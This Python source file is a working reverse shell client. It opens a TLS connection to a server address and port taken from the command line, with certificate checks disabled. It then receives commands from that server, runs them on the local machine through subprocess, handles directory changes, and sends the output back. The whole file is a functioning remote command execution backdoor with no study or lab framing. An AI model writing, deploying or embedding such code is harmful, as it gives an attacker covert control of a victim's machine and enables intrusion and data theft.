import os
import ssl
import sys
import socket
import subprocess
import shlex

SERVER_ADDR = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
SERVER_PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 5000

context = ssl.create_default_context(capath="./certs")
# for self singed
context.check_hostname = False
context.verify_mode = ssl.CERT_NONE


def run_client():
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as client:
        client.connect((SERVER_ADDR, SERVER_PORT))

        with context.wrap_socket(client) as secure_client:
            print("[*] Connected to server")

            # command execution
            cmd = ""
            while True:
                # send prompt
                prompt = f"{os.getlogin()}:{os.getcwd()}> "
                # secure_client.send(prompt.encode())

                cmd = secure_client.recv(4096).decode("utf-8").strip()

                if not cmd:
                    continue

                # exit if cmd is 'quit'
                if cmd == "quit":
                    break

                # cd with os.chdir
                if cmd.startswith("cd"):
                    try:
                        os.chdir(cmd[3:])
                        secure_client.send(f"[*] Changed: {os.getcwd()}\n\r".encode())
                    except Exception as e:
                        secure_client.send(f"[!] Error change dir: {e}".encode())
                    continue

                # execution other commands
                try:
                    cmd_args = shlex.split(cmd)
                    proc = subprocess.Popen(
                        cmd_args, stdout=subprocess.PIPE, stderr=subprocess.PIPE
                    )
                    stdout, stderr = proc.communicate()

                    if stdout or stderr:
                        secure_client.send(stdout + stderr)
                    else:
                        secure_client.send(
                            "[*] Command executed (no output)\n".encode()
                        )

                except Exception as e:
                    secure_client.send(f"{e}\n\r".encode("utf-8"))

            # closing connection
            secure_client.send("[*] Connection closed\n\r".encode("utf-8"))


if __name__ == "__main__":
    run_client()
